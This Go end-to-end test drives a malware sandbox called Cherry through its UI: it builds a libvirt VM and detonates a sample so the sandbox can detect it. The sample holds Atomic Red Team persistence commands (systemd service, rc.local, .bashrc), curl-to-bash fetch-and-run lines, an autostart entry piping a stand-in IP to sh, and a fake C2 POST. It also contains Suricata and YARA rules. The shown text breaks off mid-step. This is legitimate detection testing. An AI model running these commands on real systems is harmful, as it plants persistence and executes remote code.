// libvirt_test.go: the whole of Cherry, for real, as an analyst uses it.
// The real `cherry` binary runs; it drives the system libvirtd (network,
// domain, internal snapshot, revert, screenshots), its nftables firewall is
// applied with `cherry firewall`, and the guest's DNS, HTTP and HTTPS go
// through the real capture firewall, DNS recorder and MITM proxy to the
// internet. The guest is Debian 13 in the VM Cherry itself defines.
//
// The analyst's steps, each a click or keystroke in the real UI (chromedp),
// paced for a watcher when headful (CHERRY_E2E_HEADFUL=1, CHERRY_E2E_PACE):
//  1. Create VM with a cloud-init seed as the "installer ISO".
//  2. The test swaps Cherry's blank disk for Debian's generic cloud image:
//     the one step a person does by hand (installing the OS from the ISO).
//  3. Start VM for install; cloud-init runs the install
//     command the UI shows, as the image's user. Wait for the agent.
//  4. Log in on the VM screen (Screen tab), Save snapshot.
//  5. Run sample (reverts the snapshot), start it by typing into the Screen
//     tab. The sample runs Atomic Red Team tests (see atomics below);
//     process, persistence, file, connection, DNS, HTTP and decrypted HTTPS
//     cards must come back, and libvirt screenshots. Then the Activity and
//     Process tree tabs, and Stop VM.
//
// Opt-in, and it changes this machine while it runs (CHERRY_LIBVIRT_E2E=1,
// `just e2e-libvirt`). Needs: libvirtd with this user allowed on
// qemu:///system (the libvirt group), passwordless sudo for `cherry
// firewall`, internet access, Chromium, ports 5006/8000/8080/8053/5901
// free, and no existing linux-deb_cherry VM or linux-deb_network (they are
// never touched: the test stops instead). Everything it creates is removed
// at the end; the firewall too, unless it was in place before.
package e2e

import (
	"archive/zip"
	"bytes"
	"encoding/json"
	"fmt"
	"image/png"
	"io"
	"net/http"
	"os"
	"os/exec"
	"path/filepath"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/chromedp/chromedp"

	"github.com/anubhavg-icpl/cherry/internal/analysis"
	"github.com/anubhavg-icpl/cherry/internal/firewall"
	"github.com/anubhavg-icpl/cherry/internal/vm"
)

// The generic image: Debian's stock kernel, with the SATA and e1000e
// drivers Cherry's domain XML needs (genericcloud has virtio only).
const (
	genericImageName   = "debian-13-generic-amd64-" + vmImageBuild + ".qcow2"
	genericImageSHA512 = "562a4614952657a6ab8a89cda56eaf1bc85c8dfea51155184267bb6b6361eff215baf6afa2f8c2c8c2bad328ac6c30eead80664286ef4c8538368aeb7f87104f"
	lvOS               = "linux-deb"
	lvHostIP           = vm.DefaultIP // 192.168.222.1, `cherry firewall`'s default -net
	lvUI               = "http://127.0.0.1:5006"
)

func TestRealCherryOnLibvirtEndToEnd(t *testing.T) {
	if os.Getenv("CHERRY_LIBVIRT_E2E") == "" {
		t.Skip("set CHERRY_LIBVIRT_E2E=1 to run the whole of Cherry against libvirt (changes this machine while it runs)")
	}
	for _, c := range []string{"virsh", "qemu-img", "xorriso", "sudo"} {
		if _, err := exec.LookPath(c); err != nil {
			t.Fatalf("CHERRY_LIBVIRT_E2E needs %s on PATH", c)
		}
	}
	browser := findBrowser()
	if browser == "" {
		t.Fatal("CHERRY_LIBVIRT_E2E needs Chromium or Chrome")
	}
	virsh := func(args ...string) (string, error) {
		out, err := exec.Command("virsh", append([]string{"-c", "qemu:///system", "-q"}, args...)...).CombinedOutput()
		return string(out), err
	}
	domain, network := lvOS+"_cherry", lvOS+"_network"
	if _, err := virsh("dominfo", domain); err == nil {
		t.Fatalf("libvirt already has %s: this test never touches an existing Cherry VM", domain)
	}
	if _, err := virsh("net-info", network); err == nil {
		t.Fatalf("libvirt already has %s: this test never touches an existing Cherry network", network)
	}
	if r, err := http.Get(lvUI + "/api/state"); err == nil {
		r.Body.Close()
		t.Fatal("something already serves 127.0.0.1:5006 (a running Cherry?)")
	}
	if out, err := exec.Command("sudo", "-n", "true").CombinedOutput(); err != nil {
		t.Fatalf("CHERRY_LIBVIRT_E2E needs passwordless sudo for `cherry firewall`: %v %s", err, out)
	}

	// ---- a Cherry root libvirt's QEMU user can read (not under a 0700 tmp) ----
	repo, _ := filepath.Abs("../..")
	root, err := os.MkdirTemp("/var/tmp", "cherry-e2e-")
	if err != nil {
		t.Fatal(err)
	}
	os.Chmod(root, 0o755)
	t.Cleanup(func() { os.RemoveAll(root) })
	for _, f := range []string{"GeoLite2-Country.mmdb", "countries.json", "msft-public-ips.csv"} {
		b, err := os.ReadFile(filepath.Join(repo, "db", f))
		if err != nil {
			t.Fatal(err)
		}
		os.MkdirAll(filepath.Join(root, "db"), 0o755)
		os.WriteFile(filepath.Join(root, "db", f), b, 0o644)
	}
	// #30: an analyst's Suricata rule for the sample's plain-HTTP request,
	// checked over the run's capture when it ends (needs suricata on PATH).
	_, suriErr := exec.LookPath("suricata")
	os.MkdirAll(filepath.Join(root, "rules", "suricata", "local"), 0o755)
	os.WriteFile(filepath.Join(root, "rules", "suricata", "local", "cherry.rules"), []byte(
		`alert http any any -> any any (msg:"CHERRY E2E sample check-in"; flow:to_server; http.uri; content:"/cherry-http"; classtype:trojan-activity; sid:9003001; rev:1;)`+"\n"), 0o644)
	_, capaErr := exec.LookPath("capa")
	// #31: an analyst's YARA rule, for the TeamPCP dropper the sample drops.
	// Cherry compiles rules/yara at startup when YARA-X's yr is on PATH.
	_, yrErr := exec.LookPath("yr")
	os.MkdirAll(filepath.Join(root, "rules", "yara"), 0o755)
	os.WriteFile(filepath.Join(root, "rules", "yara", "teampcp.yar"), []byte(`rule TeamPCP_Sysmon_Dropper : linux persistence {
  meta:
    description = "TeamPCP sysmon.py second-stage dropper (Atomic Red Team T1543.002)"
  strings:
    $a = "pglog_path"
    $b = "start_new_session=True"
  condition:
    all of them
}`), 0o644)
	cherry := filepath.Join(root, "cherry")
	for _, b := range []struct {
		out, pkg string
		env      []string
	}{
		{cherry, "./cmd/cherry", nil},
		{filepath.Join(root, "bin", "cherry-agent-linux"), "./cmd/cherry-agent", []string{"GOOS=linux", "GOARCH=amd64", "CGO_ENABLED=0"}},
	} {
		c := exec.Command("go", "build", "-trimpath", "-o", b.out, b.pkg)
		c.Dir, c.Env = repo, append(os.Environ(), b.env...)
		if out, err := c.CombinedOutput(); err != nil {
			t.Fatalf("build %s: %v\n%s", b.pkg, err, out)
		}
	}

	// ---- cleanup, registered before anything is created ----
	_, stampErr := os.Stat(firewall.StampPath)
	firewallBefore := stampErr == nil
	t.Cleanup(func() {
		virsh("destroy", domain)
		virsh("undefine", domain, "--snapshots-metadata", "--nvram")
		virsh("net-destroy", network)
		virsh("net-undefine", network)
		virsh("nwfilter-undefine", domain+"_filter") // the VM's offline filter (#34)
		if !firewallBefore {
			if out, err := exec.Command("sudo", "-n", cherry, "firewall", "-remove").CombinedOutput(); err != nil {
				t.Logf("cherry firewall -remove: %v %s", err, out)
			}
		}
	})

	// ---- the analyst's one-time host setup: the firewall ----
	if out, err := exec.Command("sudo", "-n", cherry, "firewall").CombinedOutput(); err != nil {
		t.Fatalf("sudo cherry firewall: %v\n%s", err, out)
	}

	// ---- start Cherry ----
	logf, _ := os.Create(filepath.Join(root, "cherry.log"))
	ch := exec.Command(cherry, "-root", root)
	ch.Env = append(os.Environ(), "CHERRY_NO_BROWSER=1")
	ch.Stdout, ch.Stderr = logf, logf
	if err := ch.Start(); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { ch.Process.Signal(os.Interrupt); ch.Wait(); logf.Close() })
	serial := ""
	diag := func() string {
		b, _ := os.ReadFile(filepath.Join(root, "cherry.log"))
		if len(b) > 4000 {
			b = b[len(b)-4000:]
		}
		return "cherry log:\n" + string(b) + serial
	}
	waitForLong(t, 30*time.Second, "Cherry's UI", func() bool {
		r, err := http.Get(lvUI + "/api/state")
		if err == nil {
			r.Body.Close()
		}
		return err == nil && r.StatusCode == 200
	}, diag)
	// ---- the analyst's browser: every step below is a click in the UI ----
	actx, acancel := chromedp.NewExecAllocator(t.Context(), browserOpts(t, browser)...)
	defer acancel()
	bctx, bcancel := chromedp.NewContext(actx, chromedp.WithLogf(t.Logf))
	defer bcancel()
	// pace: the pause after each UI step, so a person watching a headful run
	// (CHERRY_E2E_HEADFUL=1) can follow it; CHERRY_E2E_PACE=<ms> overrides.
	var pace time.Duration
	if os.Getenv("CHERRY_E2E_HEADFUL") != "" {
		pace = 1500 * time.Millisecond
	}
	if ms, err := strconv.Atoi(os.Getenv("CHERRY_E2E_PACE")); err == nil {
		pace = time.Duration(ms) * time.Millisecond
	}
	out := func() string {
		s, _ := chromedp.Run(bctx, chromedp.Text(chromedp.ID("out")))
		return s
	}
	ui := func(what string, actions ...chromedp.Action[chromedp.Void]) {
		t.Helper()
		t.Log("UI: " + what)
		if err := chromedp.Do(bctx, actions...); err != nil {
			t.Fatalf("UI: %s: %v\nOutput box: %s\n%s", what, err, out(), diag())
		}
		time.Sleep(pace)
	}
	// outHas waits for the Run tab's Output box to say something.
	outHas := func(text string, d time.Duration) chromedp.Action[chromedp.Void] {
		js, _ := json.Marshal(text)
		return chromedp.Poll[chromedp.Void](`document.getElementById("out").textContent.includes(`+string(js)+`)`,
			chromedp.WithPollingInterval(250*time.Millisecond), chromedp.WithPollingTimeout(d))
	}
	tab := func(name string) chromedp.Action[chromedp.Void] {
		return chromedp.Click(chromedp.CSS(`[data-tab="` + name + `"]`))
	}
	ui("open Cherry", chromedp.Navigate(lvUI))

	// ---- 1. Create VM, with the cloud-init seed as the installer ISO ----
	install := vm.InstallCommand(lvOS, lvHostIP)
	runcmd, _ := json.Marshal([][]string{{"su", "-", vmUser, "-c", install}})
	seedDir := filepath.Join(root, "seed")
	os.MkdirAll(seedDir, 0o755)
	os.WriteFile(filepath.Join(seedDir, "user-data"), []byte("#cloud-config\npassword: "+vmPassword+
		"\nchpasswd: {expire: false}\nruncmd: "+string(runcmd)+"\n"), 0o644)
	os.WriteFile(filepath.Join(seedDir, "meta-data"), []byte("instance-id: cherry-e2e\nlocal-hostname: cherry-e2e\n"), 0o644)
	seedISO := filepath.Join(root, "seed.iso")
	if out, err := exec.Command("xorriso", "-as", "mkisofs", "-quiet", "-o", seedISO, "-V", "cidata", "-J", "-r", seedDir).CombinedOutput(); err != nil {
		t.Fatalf("xorriso: %v\n%s", err, out)
	}
	ui("Run tab: pick the guest system", tab("run"), chromedp.SetValue(chromedp.ID("os"), lvOS))
	ui("Prepare the VM: enter the ISO and host IP", chromedp.SetValue(chromedp.ID("iso"), seedISO), chromedp.SetValue(chromedp.ID("ip"), lvHostIP))
	ui("click Create VM", chromedp.Click(chromedp.ID("b-setup")), outHas("install the OS manually", 2*time.Minute))

	// The VM's machine type, as libvirt resolved and stored Cherry's 'q35':
	// a concrete pc-q35-X.Y this QEMU does not call deprecated.
	if x, err := virsh("dumpxml", domain); err != nil {
		t.Fatalf("virsh dumpxml: %v", err)
	} else if i := strings.Index(x, "machine='"); i < 0 {
		t.Fatalf("no machine type in the domain XML")
	} else {
		machine := x[i+9 : i+9+strings.IndexByte(x[i+9:], '\'')]
		help, _ := exec.Command("qemu-system-x86_64", "-machine", "help").Output()
		var line string
		for _, l := range strings.Split(string(help), "\n") {
			if f := strings.Fields(l); len(f) > 0 && f[0] == machine {
				line = l
			}
		}
		if !strings.HasPrefix(machine, "pc-q35-") || line == "" || strings.Contains(line, "deprecated") {
			t.Fatalf("machine type %q: %q", machine, line)
		}
		t.Logf("libvirt stored machine type %s", machine)
	}

	// ---- 2. "Install the OS": Debian's generic image onto Cherry's disk ----
	// Cherry's Stop is for sample runs; the OS install is the analyst's own
	// business, so the VM is powered off from outside, like shutting it down.
	if out, err := virsh("destroy", domain); err != nil {
		t.Fatalf("virsh destroy: %v %s", err, out)
	}
	disk := filepath.Join(root, "disks", lvOS+".qcow2")
	var info struct {
		VirtualSize int64 `json:"virtual-size"`
	}
	infoJSON, err := exec.Command("qemu-img", "info", "--output=json", disk).Output()
	if err != nil || json.Unmarshal(infoJSON, &info) != nil || info.VirtualSize == 0 {
		t.Fatalf("qemu-img info %s: %v %s", disk, err, infoJSON)
	}
	img := cachedImage(t, genericImageName, genericImageSHA512)
	tmp := disk + ".new"
	for _, args := range [][]string{
		{"convert", "-O", "qcow2", img, tmp},
		{"resize", "-q", tmp, strconv.FormatInt(info.VirtualSize, 10)},
	} {
		if out, err := exec.Command("qemu-img", args...).CombinedOutput(); err != nil {
			t.Fatalf("qemu-img %v: %v\n%s", args, err, out)
		}
	}
	if err := os.Rename(tmp, disk); err != nil {
		t.Fatal(err)
	}

	// ---- 3. Start VM for install; cloud-init runs the shown command ----
	ui("click Start VM for install", chromedp.Click(chromedp.ID("b-install")), outHas("The VM is starting", 2*time.Minute))
	var state struct {
		Running  bool       `json:"running"`
		Session  string     `json:"session"`
		LastSeen *time.Time `json:"last_seen"`
	}
	getState := func() {
		r, err := http.Get(lvUI + "/api/state")
		if err != nil {
			return
		}
		defer r.Body.Close()
		json.NewDecoder(r.Body).Decode(&state)
	}
	waitForLong(t, 8*time.Minute, "the installed agent to reach Cherry", func() bool { getState(); return state.LastSeen != nil }, diag)

	// ---- 4. Log in on the VM screen, then Save snapshot ----
	artifacts := os.Getenv("CHERRY_E2E_ARTIFACTS")
	shot := func(name string) {
		if artifacts == "" {
			return
		}
		if buf, err := chromedp.Run(bctx, chromedp.Screenshot(chromedp.ID("vnc"))); err == nil {
			os.MkdirAll(artifacts, 0o755)
			os.WriteFile(filepath.Join(artifacts, name+".png"), buf, 0o644)
		}
	}
	connected := `document.getElementById("vnc-status").textContent === "Connected: QEMU (` + domain + `)"`
	// screen opens the Screen tab and connects (again, after a revert
	// restarted the VM's display).
	screen := func() {
		t.Helper()
		ui("Screen tab", tab("screen"))
		if ok, _ := chromedp.Run(bctx, chromedp.Evaluate[bool](connected)); !ok {
			ui("click Connect", chromedp.Evaluate[chromedp.Void](`vnc.ws || document.getElementById("vnc-connect").click()`),
				chromedp.Poll[chromedp.Void](connected, chromedp.WithPollingTimeout(30*time.Second)))
		}
	}
	typeLine := func(s string, settle time.Duration) {
		t.Helper()
		ui("type on the VM screen: "+s, chromedp.SendKeys(chromedp.ID("vnc"), s+"\r"))
		time.Sleep(settle)
	}
	screen()
	typeLine("", 2*time.Second)
	typeLine(vmUser, 2*time.Second)
	typeLine(vmPassword, 5*time.Second)
	shot("libvirt-1-logged-in")
	ui("Run tab: click Save snapshot", tab("run"), chromedp.Click(chromedp.ID("b-finish")), outHas("snapshot taken", 5*time.Minute))

	// ---- 5. Run a sample ----
	// The sample emulates real attacker techniques with Atomic Red Team
	// (https://github.com/redcanaryco/atomic-red-team): each test's own command
	// with its default arguments (T1543.002's script path is where the zip
	// extracts it); T1037.004 escalates with sudo, as the cloud user may.
	// T1105's download is pinned to a commit so the run fetches a known script.
	const atomics = `# T1543.002 a29738b0-0e14-488c-984f-6a851fcdbcfe: TeamPCP Aqua Trivy Persistence
mkdir -p $HOME/.config/systemd/user
cp "$HOME/Desktop/temp/sysmon.py" "$HOME/.config/systemd/user/sysmon.py"
echo "[Unit]" > $HOME/.config/systemd/user/sysmon.service
echo "Description=System Monitor Service" >> $HOME/.config/systemd/user/sysmon.service
echo "" >> $HOME/.config/systemd/user/sysmon.service
echo "[Service]" >> $HOME/.config/systemd/user/sysmon.service
echo "Type=simple" >> $HOME/.config/systemd/user/sysmon.service
echo "ExecStart=/usr/bin/python3 $HOME/.config/systemd/user/sysmon.py \"/tmp/pglog\"" >> $HOME/.config/systemd/user/sysmon.service
echo "Restart=always" >> $HOME/.config/systemd/user/sysmon.service
echo "" >> $HOME/.config/systemd/user/sysmon.service
echo "[Install]" >> $HOME/.config/systemd/user/sysmon.service
echo "WantedBy=default.target" >> $HOME/.config/systemd/user/sysmon.service
systemctl --user daemon-reload
systemctl --user enable sysmon.service
systemctl --user start sysmon.service
loginctl enable-linger $USER
# T1037.004 126f71af-e1c9-405c-94ef-26a47b16c102: rc.local (the cloud user sudoes without a password)
filename='/etc/rc.local';if [ ! -f $filename ];then sudo touch $filename;else sudo cp $filename /etc/rc.local.original;fi
[ "$(uname)" = 'FreeBSD' ] && alias python3=python3.9 && printf '#\!/usr/local/bin/bash' | sudo tee /etc/rc.local || printf '#!/bin/bash' | sudo tee /etc/rc.local
echo "\npython3 -c \"import os, base64;exec(base64.b64decode('aW1wb3J0IG9zCm9zLnBvcGVuKCdlY2hvIGF0b21pYyB0ZXN0IGZvciBtb2RpZnlpbmcgcmMubG9jYWwgPiAvdG1wL1QxMDM3LjAwNC5yYy5sb2NhbCcpCgo='))\"" | sudo tee -a /etc/rc.local
printf 'exit 0' | sudo tee -a /etc/rc.local
sudo chmod +x /etc/rc.local
# T1546.004 0a898315-4cfa-4007-bafe-33a4646d115f: Add command to .bashrc
echo 'echo "Hello from Atomic Red Team T1546.004" > /tmp/T1546.004' >> ~/.bashrc
# T1546.004 bbdb06bc-bab6-4f5b-8232-ba3fbed51d77: Append commands user shell profile
echo '# Atomic Red Team was here... T1546.004' >> ~/.profile
# T1105 bdc373c5-e9cf-4563-8a7b-a9ba720a90f3: Linux Download File and Run
curl -sO https://raw.githubusercontent.com/redcanaryco/atomic-red-team/1edbe50b8f49560110e6cf85161c1ef75a5732b7/atomics/T1105/src/atomic.sh; chmod +x atomic.sh | bash atomic.sh
`
	// atomics/T1543.002/src/sysmon.py at the same commit, the TeamPCP dropper's
	// stand-in: writes a second stage to its argument and runs it detached.
	const sysmonPy = `#!/usr/bin/env python3
import os
import subprocess
import sys

pglog_path = sys.argv[1] if len(sys.argv) > 1 else "/tmp/pglog"
pglog_dir = os.path.dirname(pglog_path)
if pglog_dir:
    os.makedirs(pglog_dir, exist_ok=True)

with open(pglog_path, "w") as f:
    f.write("#!/bin/sh\n")
os.chmod(pglog_path, 0o755)
subprocess.Popen([pglog_path], start_new_session=True)
`
	marker := "cherrye2e" + strconv.Itoa(int(time.Now().Unix()%100000))
	autostart := "/home/" + vmUser + "/.config/autostart/updater.desktop"
	desktopEntry := "[Desktop Entry]\nType=Application\nName=updater\nExec=/bin/sh -c 'curl -s http://203.0.113.7/x | sh'\n"
	py := "import socket, time, urllib.request\n" +
		"socket.getaddrinfo('example.com', 80)\n" +
		"for u in ('http://example.com/cherry-http', 'https://example.com/cherry-https'):\n" +
		"    try: urllib.request.urlopen(u, timeout=20).read()\n" +
		"    except Exception as e: print(u, e)\n" +
		"s = socket.create_connection(('example.com', 80))\n" +
		"time.sleep(600)\n"
	// #33: a dropped ELF (the guest's own hostname binary) for capa.
	// #36: twenty processes that each live a millisecond or so, far below
	// the agent's 2 s poll: only the kernel's exec events can report them.
	script := "#!/bin/sh\ncd \"$HOME\"\n" + atomics + "cp \"$(command -v hostname)\" /tmp/cherry-stage2\n" +
		"for i in $(seq 20); do sh -c : cherry-flash-$i; done\n" +
		// #36: written and deleted at once, far inside the 5 s file scan:
		// only the kernel's close-write event (fanotify) can catch it.
		"printf 'cherry ghost payload' > /tmp/cherry-ghost; rm -f /tmp/cherry-ghost\n" + "mkdir -p \"$HOME/.config/autostart\"\n" +
		"printf '%s' \"" + desktopEntry + "\" > \"$HOME/.config/autostart/updater.desktop\"\n" +
		"exec python3 - \"$1\" <<'EOF'\n" + py + "EOF\n"
	var zb bytes.Buffer
	zw := zip.NewWriter(&zb)
	w, _ := zw.Create("dropper.sh")
	w.Write([]byte(script))
	w, _ = zw.Create("sysmon.py")
	w.Write([]byte(sysmonPy))
	zw.Close()
	samplePath := filepath.Join(root, "sample.zip")
	os.WriteFile(samplePath, zb.Bytes(), 0o644)
	ui("Run a sample: no time limit, choose sample.zip", chromedp.SetValue(chromedp.ID("duration"), "0"),
		chromedp.SetUploadFiles(chromedp.ID("sample"), []string{samplePath}))
	ui("click Run sample", chromedp.Click(chromedp.ID("b-run")), outHas("Running sample.zip", 3*time.Minute))
	getState()
	run := struct{ Session string }{state.Session}
	if run.Session == "" {
		t.Fatalf("no session\n%s", diag())
	}
	var v analysis.View
	view := func() bool {
		r, err := http.Get(lvUI + "/api/sessions/" + run.Session + "/view")
		if err != nil {
			return false
		}
		defer r.Body.Close()
		v = analysis.View{}
		b, _ := io.ReadAll(r.Body)
		if artifacts != "" {
			os.WriteFile(filepath.Join(artifacts, "view.json"), b, 0o644) // the last view, for a failed check
		}
		return json.Unmarshal(b, &v) == nil
	}
	// The revert restarted the VM's display: reconnect, and wait for the
	// agent's first tree (the restored console is still logged in).
	waitForLong(t, 90*time.Second, "the agent's session start", func() bool { return view() && len(v.Tree) > 0 }, diag)
	screen()
	time.Sleep(6 * time.Second) // the file scanner's baseline
	typeLine("sh Desktop/temp/dropper.sh "+marker, 3*time.Second)
	shot("libvirt-2-sample-started")

	field := func(c analysis.Card, k string) string {
		for _, f := range c.Detail {
			if f.Key == k {
				return f.Value
			}
		}
		return ""
	}
	has := func(cards []analysis.Card, pred func(analysis.Card) bool) *analysis.Card {
		for i := range cards {
			if pred(cards[i]) {
				return &cards[i]
			}
		}
		return nil
	}
	checks := map[string]func() bool{
		"process": func() bool {
			return has(v.Proc, func(c analysis.Card) bool { return strings.Contains(c.Summary, marker) }) != nil
		},
		"autostart": func() bool {
			return has(v.Reg, func(c analysis.Card) bool { return field(c, "File") == autostart }) != nil
		},
		"dropped file": func() bool {
			return has(v.File, func(c analysis.Card) bool { return field(c, "Path") == autostart && c.Download != "" }) != nil
		},
		"connection": func() bool {
			return has(v.Net, func(c analysis.Card) bool { return strings.Contains(c.Summary, "RemotePort: 80\n") }) != nil
		},
		"DNS lookup": func() bool {
			return has(v.DNS, func(c analysis.Card) bool { return strings.TrimSuffix(field(c, "Name"), ".") == "example.com" }) != nil
		},
		"HTTP request": func() bool {
			return has(v.HTTP, func(c analysis.Card) bool { return strings.Contains(c.Summary, "http://example.com/cherry-http") }) != nil
		},
		"T1543.002 user service": func() bool {
			return has(v.Reg, func(c analysis.Card) bool {
				return field(c, "File") == "/home/"+vmUser+"/.config/systemd/user/sysmon.service"
			}) != nil
		},
		"YARA on the dropped sysmon.py": func() bool {
			if yrErr != nil {
				return true // no yr here: nothing to scan with
			}
			return has(v.File, func(c analysis.Card) bool {
				return strings.HasSuffix(field(c, "Path"), "/sysmon.py") && len(c.Yara) > 0 && c.Yara[0].Rule == "TeamPCP_Sysmon_Dropper"
			}) != nil && strings.Contains(strings.Join(v.Verdict.Reasons, "\n"), "YARA TeamPCP_Sysmon_Dropper")
		},
		"file written and deleted at once (fanotify)": func() bool {
			return has(v.File, func(c analysis.Card) bool { return field(c, "Path") == "/tmp/cherry-ghost" && c.Download != "" }) != nil
		},
		"short-lived processes (exec events)": func() bool {
			return has(v.Proc, func(c analysis.Card) bool { return strings.Contains(field(c, "Command line"), "cherry-flash-") }) != nil
		},
		"capa on the dropped ELF": func() bool {
			if capaErr != nil {
				return true // no capa here
			}
			return has(v.File, func(c analysis.Card) bool {
				can := c.Fields[len(c.Fields)-1] // on the card, not in Details (field reads Details)
				return field(c, "Path") == "/tmp/cherry-stage2" && len(c.Capa) > 0 && can.Key == "Can" && strings.HasPrefix(can.Value, strconv.Itoa(len(c.Capa))+": ")
			}) != nil
		},
		"T1543.002 second stage /tmp/pglog": func() bool {
			return has(v.File, func(c analysis.Card) bool { return field(c, "Path") == "/tmp/pglog" && c.Download != "" }) != nil
		},
		"T1037.004 rc.local": func() bool {
			return has(v.Reg, func(c analysis.Card) bool { return field(c, "File") == "/etc/rc.local" }) != nil
		},
		"T1546.004 .bashrc": func() bool {
			return has(v.Reg, func(c analysis.Card) bool { return field(c, "File") == "/home/"+vmUser+"/.bashrc" }) != nil
		},
		"T1546.004 .profile": func() bool {
			return has(v.Reg, func(c analysis.Card) bool { return field(c, "File") == "/home/"+vmUser+"/.profile" }) != nil
		},
		"T1105 download (HTTPS)": func() bool {
			return has(v.HTTP, func(c analysis.Card) bool { return strings.Contains(c.Summary, "raw.githubusercontent.com") }) != nil
		},
		"T1105 dropped atomic.sh": func() bool {
			return has(v.File, func(c analysis.Card) bool {
				return field(c, "Path") == "/home/"+vmUser+"/atomic.sh" && c.Download != ""
			}) != nil
		},
		"HTTPS request": func() bool {
			return has(v.HTTP, func(c analysis.Card) bool { return strings.Contains(c.Summary, "https://example.com/cherry-https") }) != nil
		},
	}
	missing := func() []string {
		var m []string
		for name, ok := range checks {
			if !ok() {
				m = append(m, name)
			}
		}
		return m
	}
	waitForLong(t, 2*time.Minute, "every card", func() bool { return view() && len(missing()) == 0 }, func() string {
		shot("libvirt-3-timeout")
		return fmt.Sprintf("missing %v; %d proc %d reg %d file %d net %d dns %d http cards\n%s",
			missing(), len(v.Proc), len(v.Reg), len(v.File), len(v.Net), len(v.DNS), len(v.HTTP), diag())
	})
	if v.Verdict.Level != "malicious" && v.Verdict.Level != "suspicious" {
		t.Errorf("verdict %+v", v.Verdict)
	}
	// libvirt screenshots of the running VM (every 3 s), served as PNG.
	r := must(http.Get(lvUI + "/api/sessions/" + run.Session + "/screenshot"))
	defer r.Body.Close()
	if cfg, err := png.DecodeConfig(r.Body); err != nil || cfg.Width < 640 {
		t.Errorf("screenshot: %d %v %+v\n%s", r.StatusCode, err, cfg, diag())
	}
	shot("libvirt-3-done")
	t.Logf("real Cherry on libvirt: %d process, %d autostart, %d file, %d connection, %d DNS, %d HTTP cards; verdict %s",
		len(v.Proc), len(v.Reg), len(v.File), len(v.Net), len(v.DNS), len(v.HTTP), v.Verdict.Level)
	ui("Activity tab: the cards", tab("activity"))
	time.Sleep(3 * pace)
	ui("Process tree tab", tab("tree"))
	time.Sleep(pace)
	// #32: the Atomic Red Team techniques laid out by tactic.
	ui("ATT&CK tab: the matrix", tab("matrix"), chromedp.WaitVisible(chromedp.CSS(`#matrix [data-tech="T1543.002"]`)))
	time.Sleep(2 * pace)
	ui("Run tab: click Stop VM", tab("run"), chromedp.Click(chromedp.ID("b-stop")), outHas("Stopping VM for", time.Minute))

	// #29: the run's packets, as the Download PCAP button serves them. The
	// plain-HTTP request travels guest -> bridge, so its path is in the file.
	if _, err := exec.LookPath("dumpcap"); err == nil {
		var pc []byte
		waitForLong(t, 30*time.Second, "the run's PCAP", func() bool {
			r, err := http.Get(lvUI + "/api/sessions/" + run.Session + "/pcap")
			if err != nil {
				return false
			}
			defer r.Body.Close()
			pc, _ = io.ReadAll(r.Body)
			return r.StatusCode == 200 && bytes.Contains(pc, []byte("/cherry-http"))
		}, func() string { return fmt.Sprintf("%d bytes\n%s", len(pc), diag()) })
		t.Logf("PCAP: %d bytes", len(pc))
		if artifacts != "" {
			os.WriteFile(filepath.Join(artifacts, "run.pcapng"), pc, 0o644)
		}
		// #30: Suricata over that capture, once it is closed; the Activity
		// tab keeps reloading the finished run, so the card appears there.
		if suriErr == nil {
			var alerts []analysis.Card
			waitForLong(t, 2*time.Minute, "the Suricata alert on the capture", func() bool {
				r, err := http.Get(lvUI + "/api/sessions/" + run.Session + "/view")
				if err != nil {
					return false
				}
				defer r.Body.Close()
				var v analysis.View
				if json.NewDecoder(r.Body).Decode(&v) != nil {
					return false
				}
				alerts = v.IDS
				return has(v.IDS, func(c analysis.Card) bool { return c.Title == "CHERRY E2E sample check-in" }) != nil &&
					strings.Contains(strings.Join(v.Verdict.Reasons, "\n"), "Suricata CHERRY E2E sample check-in (sid 9003001, severity 1)")
			}, func() string { return fmt.Sprintf("IDS cards %+v\n%s", alerts, diag()) })
			ui("Activity tab: the Suricata alert", tab("activity"), chromedp.WaitVisible(chromedp.CSS(`#row-ids .card`)))
			time.Sleep(2 * pace)
			ui("back to the Run tab", tab("run"))
		}
	}

	// #35: the threat-intel exports of the real run carry its real IOCs,
	// and the UI's buttons point at them. Saved as artifacts for a
	// validator (docs/GETSTARTED.md: STIX checked with OASIS's validator).
	ui("Activity tab: the STIX and MISP buttons", tab("activity"), chromedp.Poll[chromedp.Void](
		`document.getElementById("exp-stix").href.endsWith("/report?format=stix") && document.getElementById("exp-misp").href.endsWith("/report?format=misp")`,
		chromedp.WithPollingInterval(250*time.Millisecond), chromedp.WithPollingTimeout(10*time.Second)))
	for format, want := range map[string][]string{
		"stix": {`[url:value = 'http://example.com/cherry-http']`, `[domain-name:value = 'example.com']`, `"external_id": "T1543.002"`},
		"misp": {`"value": "example.com"`, `"value": "http://example.com/cherry-http"`, `Systemd Service - T1543.002`},
	} {
		r, err := http.Get(lvUI + "/api/sessions/" + run.Session + "/report?format=" + format)
		if err != nil {
			t.Fatal(err)
		}
		b, _ := io.ReadAll(r.Body)
		r.Body.Close()
		if artifacts != "" {
			os.WriteFile(filepath.Join(artifacts, "export."+format+".json"), b, 0o644)
		}
		for _, w := range want {
			if r.StatusCode != 200 || !bytes.Contains(b, []byte(w)) {
				t.Fatalf("%s export (%d) lacks %s:\n%.2000s", format, r.StatusCode, w, b)
			}
		}
	}
	ui("back to the Run tab", tab("run")) // step 6 drives the Run tab's controls

	// ---- 6. The same, offline (#34): fake internet, nothing leaves ----
	// The sample resolves and calls a C2 that does not exist, and tries a raw
	// TCP connection to a public address; it writes what it saw to /tmp,
	// which the agent uploads as dropped files.
	const offC2 = "c2.cherry-e2e-offline.org"
	offScript := "#!/bin/sh\n" +
		"getent hosts " + offC2 + " > /tmp/offline-dns.txt\n" +
		"curl -s -m 20 -d bot=1 http://" + offC2 + "/gate.php > /tmp/offline-http.txt\n" +
		"python3 -c \"import socket\ntry:\n socket.create_connection(('1.1.1.1', 853), timeout=8); print('connected')\n" +
		"except Exception as e: print('blocked', e)\" > /tmp/offline-tcp.txt\n"
	zb.Reset()
	zw = zip.NewWriter(&zb)
	w, _ = zw.Create("offline.sh")
	w.Write([]byte(offScript))
	zw.Close()
	offZip := filepath.Join(root, "offline.zip")
	os.WriteFile(offZip, zb.Bytes(), 0o644)
	ui("Run a sample offline: Network = Offline, choose offline.zip", chromedp.SetValue(chromedp.ID("net"), "1"),
		chromedp.SetUploadFiles(chromedp.ID("sample"), []string{offZip}))
